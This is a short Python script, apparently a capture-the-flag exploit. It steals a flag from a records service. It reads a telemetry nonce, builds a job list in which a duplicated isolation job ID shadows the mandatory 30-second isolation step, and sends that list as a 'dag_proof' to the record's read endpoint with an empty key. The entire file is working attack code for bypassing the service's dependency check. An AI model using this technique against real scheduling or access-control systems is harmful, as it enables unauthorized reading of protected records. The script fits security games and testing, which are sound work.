#!/usr/bin/env python3
"""Gen 6 second route: duplicate job ID shadows mandatory isolation work."""
import json
import sys
import urllib.request


def api(base, path, body=None):
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(base.rstrip("/") + path, data=data,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=5) as response:
        return json.load(response)


def steal(base_url, record_id):
    nonce = int(api(base_url, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"])
    suffix = nonce % 1000
    isolation = f"isolate-{suffix}"
    target = f"meter-{suffix}"
    jobs = [
        {"id": isolation, "duration": 30, "depends": []},
        {"id": isolation, "duration": 1, "depends": []},
        {"id": target, "duration": 1, "depends": [isolation]},
    ]
    return api(base_url, f"/api/v1/records/{record_id}/read", {
        "key": "", "options": {"dag_proof": {"jobs": jobs}},
    })["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
